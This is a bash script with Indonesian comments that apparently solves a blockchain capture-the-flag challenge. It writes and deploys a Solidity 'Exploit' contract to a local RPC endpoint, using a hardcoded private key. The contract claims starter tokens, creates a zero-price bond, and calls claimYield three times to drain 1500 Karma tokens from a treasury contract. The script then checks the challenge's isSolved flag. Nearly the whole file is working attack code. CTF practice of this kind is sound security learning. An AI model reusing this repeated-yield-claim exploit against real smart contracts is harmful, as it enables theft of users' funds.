#!/bin/bash

# ==========================================
# 1. KONFIGURASI DATA BARU
# ==========================================

# Path Binary Foundry
# Sesuaikan jika lokasi cast/forge Anda berbeda
CAST=~/.foundry/bin/cast
FORGE=~/.foundry/bin/forge

# Cek apakah binary ada
if [ ! -f "$FORGE" ]; then
    echo "Warning: Foundry tidak ditemukan di ~/.foundry/bin/. Mencoba path global..."
    FORGE=forge
    CAST=cast
fi

# --- DATA DARI USER ---
export RPC="http://localhost:8781/8b3f32b8-9f24-4562-bbdf-34a5c57a55d7"
export PK="7fb095a5e8375eb479d53154fd21eb49292c5c813033f24bfc6efb373c06388a"
export SETUP="0xcfC32536B6512Ed5502B5Aeb7a1D773F722597D4"

# Kita derive alamat dari PK untuk memastikan akurasi saat verifikasi
PLAYER_ADDRESS=$($CAST wallet address --private-key $PK)
# Seharusnya hasilnya: 0x24d9c2c27804848bA6Fd271469B1202Aa3C5672d

echo "--- Starting Exploit ---"
echo "Target Setup   : $SETUP"
echo "Player Address : $PLAYER_ADDRESS"
echo "RPC URL        : $RPC"

# ==========================================
# 2. PERSIAPAN FILE & CONFIG
# ==========================================

# Bersihkan sisa build lama
rm -rf out cache
rm -f foundry.toml
mkdir -p src

# [PENTING] Buat foundry.toml agar forge tahu lokasi src
cat <<EOF > foundry.toml
[profile.default]
src = "src"
out = "out"
libs = ["lib"]
solc = "0.8.20"
EOF

# Buat file Exploit.sol
cat <<EOF > src/Exploit.sol
// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.20;

interface ISetup {
    function karma() external view returns (address);
    function treasury() external view returns (address);
    function claim() external;
}

interface IKarma {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface ITreasury {
    function issueBond(uint256 yield, uint256 lockDuration, uint256 bondPrice) external returns (uint256);
    function buyBond(uint256 bondId) external;
    function claimYield(uint256 bondId) external;
}

contract Exploit {
    ISetup setup;
    IKarma karma;
    ITreasury treasury;

    uint256 bondId;

    constructor(address _setup) {
        setup = ISetup(_setup);
        karma = IKarma(setup.karma());
        treasury = ITreasury(setup.treasury());
    }

    function solvePart1() external {
        // 1. Ambil modal 500
        setup.claim();
        // 2. Buat bond jebakan
        karma.approve(address(treasury), 500e18);
        bondId = treasury.issueBond(500e18, 1, 0);
        // 3. Join bond
        treasury.buyBond(bondId);
    }

    function solvePart2() external {
        // 4. Kuras Treasury (Yield 500 * 3 = 1500)
        treasury.claimYield(bondId);
        treasury.claimYield(bondId);
        treasury.claimYield(bondId);
        // 5. Transfer ke player
        karma.transfer(msg.sender, 1500e18);
    }
}
EOF

# ==========================================
# 3. KOMPILASI & DEPLOY
# ==========================================

echo "Compiling..."
$FORGE build --force

if [ ! -f "out/Exploit.sol/Exploit.json" ]; then
    echo "Error: Output JSON tidak ditemukan! Cek log error di atas."
    exit 1
fi

echo "Deploying Exploit Contract..."
ARGS=$($CAST abi-encode "constructor(address)" $SETUP)
BYTECODE_OBJ=$(jq -r .bytecode.object out/Exploit.sol/Exploit.json)
BYTECODE="${BYTECODE_OBJ}${ARGS:2}"

JSON_RES=$($CAST send --rpc-url $RPC --private-key $PK --gas-limit 3000000 --json --create $BYTECODE)
EXPLOIT_ADDR=$(echo "$JSON_RES" | jq -r .contractAddress)

if [ "$EXPLOIT_ADDR" == "null" ] || [ -z "$EXPLOIT_ADDR" ]; then
    echo "Error: Gagal deploy Exploit."
    echo "Response: $JSON_RES"
    exit 1
fi
echo "Exploit Deployed at: $EXPLOIT_ADDR"

# ==========================================
# 4. EKSEKUSI SERANGAN
# ==========================================

echo "Executing solvePart1()..."
$CAST send $EXPLOIT_ADDR "solvePart1()" --rpc-url $RPC --private-key $PK --gas-limit 1000000

echo "Waiting for bond maturity (sleeping 2s)..."
sleep 2

echo "Executing solvePart2()..."
$CAST send $EXPLOIT_ADDR "solvePart2()" --rpc-url $RPC --private-key $PK --gas-limit 1000000

# ==========================================
# 5. VERIFIKASI
# ==========================================

echo "Verifying solution..."

# Cek status solved menggunakan --from PLAYER_ADDRESS
IS_SOLVED=$($CAST call $SETUP "isSolved()(bool)" --rpc-url $RPC --from $PLAYER_ADDRESS)

echo "Is Solved? $IS_SOLVED"

if [ "$IS_SOLVED" == "true" ]; then
    echo "SUCCESS: Challenge Solved!"
else
    echo "FAILURE: Challenge not solved."
    
    # Debugging saldo jika gagal
    KARMA_ADDR=$($CAST call $SETUP "karma()(address)" --rpc-url $RPC)
    BALANCE=$($CAST call $KARMA_ADDR "balanceOf(address)(uint256)" $PLAYER_ADDRESS --rpc-url $RPC)
    DEC_BALANCE=$($CAST to-dec $BALANCE)
    echo "DEBUG: Saldo Karma Player ($PLAYER_ADDRESS): $DEC_BALANCE"
    echo "Target: 1500000000000000000000"
    exit 1
fi